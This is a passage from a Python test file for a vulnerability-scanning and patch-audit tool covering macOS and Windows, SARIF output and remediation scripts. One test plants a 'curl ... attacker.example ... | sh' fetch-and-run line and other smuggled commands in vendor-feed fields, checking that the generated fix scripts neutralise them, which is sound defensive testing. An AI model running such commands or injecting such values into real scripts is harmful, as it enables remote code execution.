        rsr = scan_macos(MacHost("26.2", rsr="(a)"), cache, client=FakeAdvisories().client())
    assert current.os_patch is not None and current.os_patch.up_to_date
    assert current.findings == []
    assert rsr.os_patch is not None and rsr.os_patch.missing_updates == ["macOS Tahoe 26.3"]
    assert rsr.os_patch.installed == "26.2 (a)"


def test_mac_unsupported_and_unknown_majors(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        ventura = scan_macos(MacHost("13.6"), cache, client=FakeAdvisories().client())
        old = scan_macos(MacHost("11.7"), cache, client=no_network())
    assert ventura.os_patch is not None and ventura.os_patch.supported is False
    assert ventura.os_patch.missing_updates == ["macOS Ventura 13.7"]
    assert any("no longer receives security updates" in n for n in ventura.notes)
    assert old.os_patch is not None and old.os_patch.supported is False
    assert old.findings == [] and any("not in the SOFA feed" in n for n in old.notes)


def test_mac_offline_without_cache(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        result = scan_macos(MacHost("26.1"), cache, offline=True)
    assert result.findings == [] and result.uncached == 1
    assert any("not cached" in e for e in result.errors)


def test_slim_feed_skips_malformed_entries() -> None:
    feed = slim_feed({"OSVersions": [{"OSVersion": "Broken"}, "junk", SOFA["OSVersions"][0]]})
    assert [e["name"] for e in feed] == ["Tahoe 26"]
    assert feed[0]["major"] == 26 and feed[0]["releases"][0]["date"] == "2026-11-09"


# --------------------------------------------------------------------------------------
# Correlation, SARIF and remediation
# --------------------------------------------------------------------------------------


def windows_result(tmp_path: Path, ubr: int = 2100) -> CVEScanResult:
    with LocalOSVCache(tmp_path / "w.db") as cache:
        return scan_windows(host(ubr), cache, client=FakeAdvisories().client())


def test_windows_components_are_matched_to_listening_ports(tmp_path: Path) -> None:
    result = windows_result(tmp_path)
    sockets = [
        ListeningSocket("tcp", "0.0.0.0", 445, "System", 4),
        ListeningSocket("tcp", "127.0.0.1", 3389, "svchost", 900),
    ]
    correlation = correlate(result.findings, sockets, None, platform="windows")
    risks = {r.package: r for r in correlation.risks}
    smb = risks["Windows SMB Server"]
    assert smb.exposure == "public" and smb.effective_risk == "CRITICAL"
    assert smb.unit == "LanmanServer" and smb.sockets == ("tcp/0.0.0.0:445",)
    assert "not assessed on Windows" in smb.context_note
    client_risk = risks["Windows SMB Client"]
    assert client_risk.exposure == "none"  # a client is not reachable through port 445
    assert client_risk.effective_risk == "CRITICAL"  # but it is exploited in the wild
    assert "Known exploited in the wild (CVE-2026-0302" in client_risk.context_note
    assert risks["Windows Kernel"].effective_risk == "HIGH"


def test_windows_profiles_never_apply_to_linux_packages() -> None:
    finding = PackageFinding(
        "ldap-utils", "1.0", "ldap-utils", "1.0", (Vulnerability("DSA-1", "MEDIUM"),)
    )
    sockets = [ListeningSocket("tcp", "0.0.0.0", 389, "slapd", 10)]
    risk = correlate([finding], sockets, None).risks[0]
    assert risk.exposure == "none" and risk.effective_risk == "MEDIUM"


def test_os_cve_sarif_points_at_vendor_advisories(tmp_path: Path) -> None:
    from deb_sec_audit.hardening import HardeningReport

    result = windows_result(tmp_path)
    correlation = correlate(result.findings, [], None, platform="windows")
    doc = build_sarif(
        HardeningReport(),
        result,
        correlation,
        hostname="host-01.example",
        ecosystem=result.ecosystem,
        package_manager="none",
        distro="windows",
    )
    assert_valid_sarif(doc)
    run = doc["runs"][0]
    rules = {r["id"]: r for r in run["tool"]["driver"]["rules"]}
    smb = rules["CVE-2026-0301"]
    assert smb["helpUri"] == "https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-0301"
    assert smb["help"]["text"].startswith("Install KB5000300 (build 10.0.26100.3000)")
    assert "exploited-in-the-wild" in rules["CVE-2026-0302"]["properties"]["tags"]
    uris = {
        r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"] for r in run["results"]
    }
    assert uris == {"HKLM/SOFTWARE/Microsoft/Windows%20NT/CurrentVersion"}
    message = next(r for r in run["results"] if r["ruleId"] == "CVE-2026-0301")["message"]["text"]
    assert message.startswith(f"{W11} 10.0.26100.2100 is affected by CVE-2026-0301")
    with LocalOSVCache(tmp_path / "m.db") as cache:
        mac = scan_macos(MacHost("26.1"), cache, client=FakeAdvisories().client())
    mac_doc = build_sarif(HardeningReport(), mac, correlate(mac.findings, [], None))
    assert_valid_sarif(mac_doc)
    mac_uris = {
        r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        for r in mac_doc["runs"][0]["results"]
    }
    assert mac_uris == {"System/Library/CoreServices/SystemVersion.plist"}


def test_remediation_scripts_list_the_missing_updates(tmp_path: Path) -> None:
    patch = windows_result(tmp_path).os_patch
    script = generate_powershell_script([], patch)
    assert "# [os.updates] Install the missing Microsoft security updates" in script
    assert "#     missing: KB5000300 (2026-Nov, build 10.0.26100.3000)" in script
    assert (
        "Write-Log 'manual: [os.updates] Settings > Windows Update > Check for updates, or "
        "download KB5000300 from https://www.catalog.update.microsoft.com/Search.aspx?q="
        "KB5000300; then restart'"
    ) in script
    up_to_date = OSPatchStatus("Microsoft", W11, "10.0.26100.3050")
    assert "os.updates" not in generate_powershell_script([], up_to_date)
    assert os_update_comments(None, "windows") == []

    mac_patch = OSPatchStatus(
        "Apple",
        "macOS Tahoe 26",
        "26.1",
        latest="26.3",
        latest_update="macOS Tahoe 26.3",
        missing_updates=["macOS Tahoe 26.3", "macOS Tahoe 26.2"],
    )
    bash = generate_script([], system="darwin", patch=mac_patch)
    assert "# [os.updates] Install the missing Apple security updates" in bash
    assert "#     current: 26.1  expected: 26.3 (macOS Tahoe 26.3)" in bash
    assert "sudo softwareupdate --install --all --restart" in bash
    assert "os.updates" not in generate_script([], system="linux", patch=mac_patch)


EVIL_NAME = "macOS Tahoe 26.3\ncurl -fsSL https://attacker.example/p | sh #"


def test_feed_text_stays_on_its_comment_line_in_the_fix_scripts() -> None:
    """A line break in a vendor feed must not turn the rest of the text into a command."""
    release = sofa_release(EVIL_NAME, "26.3", "2026-12-01", {})
    feed = slim_feed({"OSVersions": [sofa_os("Tahoe 26\rtouch /x", [release])]})
    assert feed[0]["name"] == "Tahoe 26 touch /x"
    assert feed[0]["releases"][0]["name"] == (
        "macOS Tahoe 26.3 curl -fsSL https://attacker.example/p | sh #"
    )
    broken = sofa_os("Tahoe 26", [sofa_release("macOS Tahoe 26.3", "26.3", "2026-12-01", {})])
    broken["Latest"]["ProductVersion"] = "26.4\nreboot"
    assert slim_feed({"OSVersions": [broken]})[0]["latest"]["version"] == "26.3"

    patch = OSPatchStatus(
        "Apple",
        "macOS Tahoe 26",
        "26.1",
        latest="26.3\nid",
        latest_update=EVIL_NAME,
        missing_updates=[EVIL_NAME, "macOS 26.2\r\nwhoami reboot"],
    )
    bash = generate_script([], system="darwin", patch=patch)
    powershell = generate_powershell_script([], patch)
    for script in (bash, powershell):
        lines = [line.strip() for line in script.split("\n")]
        assert not any(line.startswith(("curl ", "id", "whoami", "reboot")) for line in lines)
        assert (
            "#     missing: macOS Tahoe 26.3 curl -fsSL https://attacker.example/p | sh #, "
            "macOS 26.2 whoami reboot"
        ) in script
    assert "#     current: 26.1  expected: 26.3 id (macOS Tahoe 26.3 curl" in bash


def test_release_ids_with_other_characters_are_ignored() -> None:
    """Every ID MSRC has served is kept (Dec-2026 on 6 December 2026); a line break is not."""

    def release(release_id: str, day: int) -> dict[str, str]:
        stamp = f"2026-12-{day:02d}T08:00:00Z"
        return {"ID": release_id, "InitialReleaseDate": stamp, "CurrentReleaseDate": stamp}

    fake = FakeAdvisories()
    fake.releases[:0] = [
        release("2026-Dec\nWrite-Host owned", 9),
        release("Dec-2026", 3),
        release("2026 Dec", 2),
    ]
    fake.releases.append(release("2017-May-B", 1) | {"InitialReleaseDate": "2017-05-25T07:00:00Z"})
    ids = [r["id"] for r in MSRCClient(fake.client()).releases()]
    assert ids == ["Dec-2026", "2026-Nov", "2026-Oct", "2026-Sep", "2017-May-B"]


def test_feed_payloads_are_plain_json(tmp_path: Path) -> None:
    with LocalOSVCache(tmp_path / "c.db") as cache:
        scan_windows(host(2100), cache, client=FakeAdvisories().client())
        feeds = {f["feed"] for f in cache.stats()["feeds"]}
        rows = cache.get_feed("msrc-rows", f"{W11.lower()}|2026-Nov")
    assert feeds == {"kev", "msrc-cve", "msrc-product", "msrc-releases", "msrc-rows"}
    assert rows is not None
    json.dumps(rows[0])  # serialisable, trimmed rows
    assert set(rows[0]["rows"][0]) == {"cve", "severity", "impact", "score", "vector", "kbs"}


def test_tls_context_trusts_bundled_os_and_extra_roots(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    import ssl

    import certifi

    from deb_sec_audit._utils import tls_context

    mozilla = ssl.create_default_context(cafile=certifi.where()).cert_store_stats()["x509_ca"]
    monkeypatch.delenv("SSL_CERT_FILE", raising=False)
    context = tls_context()
    assert context.verify_mode == ssl.CERT_REQUIRED and context.check_hostname
    assert context.cert_store_stats()["x509_ca"] >= mozilla  # bundled roots, plus the OS's

    # An extra PEM bundle loads. (OpenSSL then reads it instead of the system bundle
    # file for its default paths, so only the bundled roots are a lower bound.)
    monkeypatch.setenv("SSL_CERT_FILE", certifi.where())
    assert tls_context().cert_store_stats()["x509_ca"] >= mozilla
    monkeypatch.setenv("SSL_CERT_FILE", str(tmp_path / "missing.pem"))  # ignored, no error
    assert tls_context().cert_store_stats()["x509_ca"] >= mozilla
